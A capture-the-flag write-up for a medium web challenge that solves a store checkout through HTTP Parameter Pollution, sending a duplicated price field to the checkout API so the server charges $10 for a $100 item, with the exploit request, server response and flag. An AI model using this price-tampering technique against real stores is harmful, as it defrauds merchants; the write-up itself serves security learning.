# The Last Price

> **Solved by:** DR.5TR4NG3.exe ([**Parag Patel**](https://www.linkedin.com/in/paragpatel-soc))  
> **Team name:** AV3NG3RS.exe  
> **Site:** [av3ng3rs-exe.vercel.app](https://av3ng3rs-exe.vercel.app/)

**Category:** Web (Medium, 200 pts)

## Challenge

A store gives new users $10 in welcome credit. The catalog has a $100 travel bag and a $10 dumbbell. The dumbbell is affordable, but it won't reveal the flag. Can you complete the travel-bag order and uncover what the checkout is hiding? Submit it in the format `HSCTF{...}`.

Hint: Changing the travel bag's price directly gets rejected. Consider how the checkout handles a parameter when it appears more than once.

## Steps

### Step 1: Inspect the checkout flow

Opening the store page shows the Travel Bag priced at $100, with only $10 of welcome credit available. The visible checkout form sends two hidden fields:

```html
<input type="hidden" name="item" value="travel-bag"/>
<input type="hidden" name="price" value="100"/>
```

Editing this value directly in the DOM and resubmitting the form gets silently overwritten — the React app rebuilds the form data itself before sending it, so DOM edits don't survive.

### Step 2: Read the client-side checkout logic

Pulling the page's JS bundle (`view-source:` / Next.js chunk) shows exactly how the request is built:

```js
let t = new FormData(e.currentTarget),
    r = new URLSearchParams({
        item: String(t.get("item") ?? ""),
        price: String(t.get("price") ?? "")
    });

fetch("/api/web/04/checkout", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: r
});
```

`FormData.get()` only ever returns the *first* matching field, so any duplicate `price` input added to the DOM gets collapsed before the request is even sent. The real target isn't the DOM — it's the raw POST body to `/api/web/04/checkout`.

### Step 3: Exploit via HTTP Parameter Pollution (HPP)

Bypassing the page's JS entirely and sending a raw `application/x-www-form-urlencoded` body with the `price` parameter duplicated, from the DevTools Console:

```js
fetch("/api/web/04/checkout", {
  method: "POST",
  headers: { "Content-Type": "application/x-www-form-urlencoded" },
  body: "item=travel-bag&price=100&price=10"
})
.then(r => r.json())
.then(console.log);
```

### Step 4: Confirm the response

The server-side parser takes the *last* occurrence of the duplicated `price` key, charging $10 instead of $100 — while the item is still fulfilled as the travel bag:

```json
{
  "item": "travel-bag",
  "charged": 10,
  "balance": 0,
  "flag": "HSCTF{http_p4r4m3t3r_t4mp3r1ng_0xs864}"
}
```

### Step 5: Get the flag

```
HSCTF{http_p4r4m3t3r_t4mp3r1ng_0xs864}
```

## What I learned

Client-side validation and even client-side request construction (like `FormData.get()` collapsing duplicates) say nothing about how the *server* parses the same data. HTTP Parameter Pollution works precisely because different layers of a stack — frontend JS, body parsers, backend logic — can each pick a different value when a key is repeated. Always test the raw request to the API directly instead of trusting what the UI lets you do.

---

**End**
